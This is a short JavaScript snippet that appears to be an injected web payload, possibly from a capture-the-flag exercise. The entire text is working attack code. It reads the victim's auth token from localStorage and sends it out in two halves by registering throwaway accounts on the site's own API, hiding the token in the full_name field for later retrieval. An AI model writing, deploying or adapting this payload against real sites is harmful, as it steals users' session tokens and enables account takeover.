(function () {
  var t = localStorage.getItem("token") || "NOTOKEN";
  function reg(uname, blob) {
    fetch("/api/register", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        username: uname, password: "flag123",
        email: uname + "@x.com",
        full_name: String(blob).slice(0, 240)
      })
    });
  }
  reg("pe_tokA", "TOKA:" + t.slice(0, 230));
  reg("pe_tokB", "TOKB:" + t.slice(230));
})();
